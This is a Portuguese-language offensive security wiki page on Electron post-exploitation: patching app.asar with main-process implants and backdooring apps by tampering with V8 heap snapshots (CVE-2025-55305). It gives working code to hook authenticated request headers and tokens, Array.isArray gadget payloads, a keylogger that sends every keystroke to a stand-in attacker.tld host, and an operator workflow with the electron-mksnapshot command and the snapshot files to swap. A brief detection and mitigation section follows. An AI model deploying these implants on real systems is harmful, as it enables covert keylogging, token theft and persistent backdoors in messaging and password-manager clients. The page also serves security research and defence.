# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Injeção local de código e adulteração de snapshots no Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Injeção local de código no Electron

Se você puder modificar ou instrumentar um aplicativo Electron instalado localmente, talvez consiga fazê-lo executar JavaScript arbitrário. Consulte:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Para uma superfície de depuração do inspetor local do Node ou do Chromium DevTools, consulte [Abuso do inspetor do Node/depuração do CEF](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Pós-exploração: implantes no ASAR/processo principal

Se obtiver **acesso de gravação** ao diretório de recursos de um aplicativo Electron, uma técnica de pós-exploração muito prática é **corrigir `app.asar`** (ou o ponto de entrada JS que ele carrega) e esperar que o usuário reinicie o aplicativo. Ao contrário de um XSS restrito ao processo de renderização, o código carregado pelo **processo principal** é executado no **ambiente de execução do Node.js** do aplicativo, portanto geralmente pode acessar o **sistema de arquivos**, iniciar comandos, interceptar APIs do Electron, e inspecionar o estado autenticado do aplicativo.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Fluxo de trabalho típico:

1. Extraia `app.asar` e identifique o arquivo de inicialização real em `package.json` (`main`) ou na lógica de inicialização existente.
2. Adicione um pequeno carregador no **processo principal** (ou um gancho de preload/processo principal) e reempacote o arquivo.
3. Espere o aplicativo iniciar novamente e use o implante para capturar dados de execução depois que o usuário desbloquear ou se autenticar no aplicativo de desktop.

Exemplo mínimo de correção da inicialização:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Implicações práticas:

- **Roubo de dados de clientes confiáveis**: assim que o aplicativo de desktop descriptografa ou carrega dados para o usuário, o implante pode lê-los no ambiente de execução. É por isso que **clientes de mensagens com E2EE** (Signal/Slack/Mattermost) e **gerenciadores de cofres/segredos** continuam sendo alvos interessantes na camada do endpoint.
- **Abuso de sessão/token**: implantes no Electron podem roubar cookies do aplicativo, tokens bearer, cabeçalhos de requisição, arquivos de espaço de trabalho ou credenciais de repositórios expostos ao cliente em execução (por exemplo, extensões autenticadas do VS Code ou integrações com Git).
- **Pivotamento pelo contexto da vítima**: um aplicativo modificado pode atuar como proxy para requisições por meio da estação de trabalho da vítima, reutilizando o IP, a impressão digital TLS e a sessão do aplicativo da vítima, em vez de apenas exfiltrar tokens brutos.

> [!NOTE]
> Se o alvo habilitar **integridade do ASAR** / **OnlyLoadAppFromAsar** ou **fuses** do Electron reforçados, talvez seja necessário usar outra técnica local de carregamento de código (por exemplo, abuso de fuses ou adulteração de snapshots). Consulte a página de injeção específica para macOS para ver mais opções de implantes locais e detalhes sobre fuses.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Backdoor local por adulteração de snapshot do heap do V8 (Electron/Chromium) – CVE-2025-55305

Aplicativos baseados em Electron e Chromium desserializam na inicialização um snapshot pré-compilado do heap do V8 (`v8_context_snapshot.bin` e, opcionalmente, `browser_v8_context_snapshot.bin`) para inicializar cada isolate do V8 (principal, preload, renderizador). Historicamente, os fuses de integridade do Electron não consideravam esses snapshots como conteúdo executável, de modo que eles escapavam tanto da aplicação de integridade baseada em fuses quanto das verificações de assinatura de código do sistema operacional. Como resultado, substituir o snapshot em uma instalação gravável pelo usuário permitia a execução de código persistente e furtiva dentro do aplicativo, sem modificar os binários assinados nem o ASAR.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Pontos principais

- Lacuna de integridade: `EnableEmbeddedAsarIntegrityValidation` e `OnlyLoadAppFromAsar` validam o JavaScript do aplicativo dentro do ASAR, mas não abrangiam snapshots do heap do V8 (CVE-2025-55305). O Chromium também não verifica a integridade dos snapshots.<sup>[[3]](#references)[[4]](#references)</sup>
- Pré-condições do ataque: gravação local de arquivos no diretório de instalação do aplicativo. Isso é comum em sistemas nos quais aplicativos Electron ou navegadores Chromium são instalados em caminhos graváveis pelo usuário (por exemplo, %AppData%\Local no Windows; /Applications, com ressalvas, no macOS).
- Efeito: execução confiável de JavaScript do invasor em qualquer isolate, corrompendo um recurso interno frequentemente usado (um “gadget”), o que permite persistência e evasão da verificação de assinatura de código.
- Superfície afetada: aplicativos Electron (mesmo com fuses habilitados) e navegadores baseados em Chromium que carregam snapshots de locais graváveis pelo usuário.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Como gerar um snapshot malicioso sem compilar o Chromium

- Use o pacote pré-compilado `electron-mksnapshot` para compilar um payload JS em um snapshot e substituir o arquivo `v8_context_snapshot.bin` do aplicativo.<sup>[[5]](#references)[[6]](#references)</sup>

Payload mínimo que gera uma exceção quando `Array.isArray` é chamado:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Roteamento de payload com reconhecimento de isolate (executa códigos diferentes no processo principal e no renderizador)

- Detecção do processo principal: globais exclusivos do Node, como `process.pid`, `process.binding()` ou `process.dlopen`, estão presentes no isolate do processo principal.
- Detecção do navegador/renderizador: globais exclusivos do navegador, como `alert`, estão disponíveis durante a execução no contexto de um documento.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Exemplo de gadget que verifica uma vez os recursos do Node no processo principal

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>PoC de roubo de dados no contexto do renderizador/navegador (por exemplo, Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Fluxo de trabalho do operador

1) Escreva `payload.js` para corromper um recurso interno comum (por exemplo, `Array.isArray`) e, opcionalmente, ramificar a execução conforme o isolate.
2) Compile o snapshot sem os fontes do Chromium, usando uma versão principal do `electron-mksnapshot` correspondente à versão principal do Electron de destino:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Substitua os arquivos de snapshot do aplicativo de destino conforme a configuração do fuse:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (usado por processos que não são o principal e pelo processo principal, a menos que o fuse separate-browser-snapshot esteja habilitado)
   - `browser_v8_context_snapshot.bin` (usado pelo processo principal quando `LoadBrowserProcessSpecificV8Snapshot` está habilitado)
4) Inicie o aplicativo; o gadget será executado sempre que o recurso interno escolhido for usado.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Observações e considerações

- Evasão de verificações de integridade/assinatura: os arquivos de snapshot não são tratados como executáveis nativos pelas verificações de assinatura de código e, historicamente, não eram abrangidos pelos fuses do Electron nem pelos controles de integridade do Chromium.
- Persistência: substituir o snapshot em uma instalação gravável pelo usuário normalmente persiste após reinicializações do aplicativo e faz com que ele pareça legítimo e assinado.
- Navegadores Chromium: o mesmo conceito de adulteração se aplica ao Chrome e seus derivados instalados em locais graváveis pelo usuário. O Chrome conta com outras medidas de mitigação de integridade, mas exclui explicitamente ataques locais físicos de seu modelo de ameaças.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Detecção e mitigação

- Trate snapshots como conteúdo executável e inclua-os na aplicação das verificações de integridade (correção da CVE-2025-55305).
- Prefira locais de instalação graváveis apenas por administradores; estabeleça uma linha de base e monitore os hashes de `v8_context_snapshot.bin` e `browser_v8_context_snapshot.bin`.
- Detecte a adulteração de funções internas no início da execução e alterações inesperadas nos snapshots; gere alertas quando os snapshots desserializados não corresponderem aos valores esperados.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [JS-Tap v3: pós-exploração de endpoints com implantes JavaScript](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Como subverter verificações de integridade do código para instalar backdoors locais no Signal, 1Password, Slack e outros](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Fusíveis do Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Integridade do ASAR do Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Snapshots de inicialização personalizados do V8](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: desativar o carregamento de código não assinado (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Perguntas frequentes sobre segurança do Chrome: ataques com acesso físico local estão fora do escopo](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
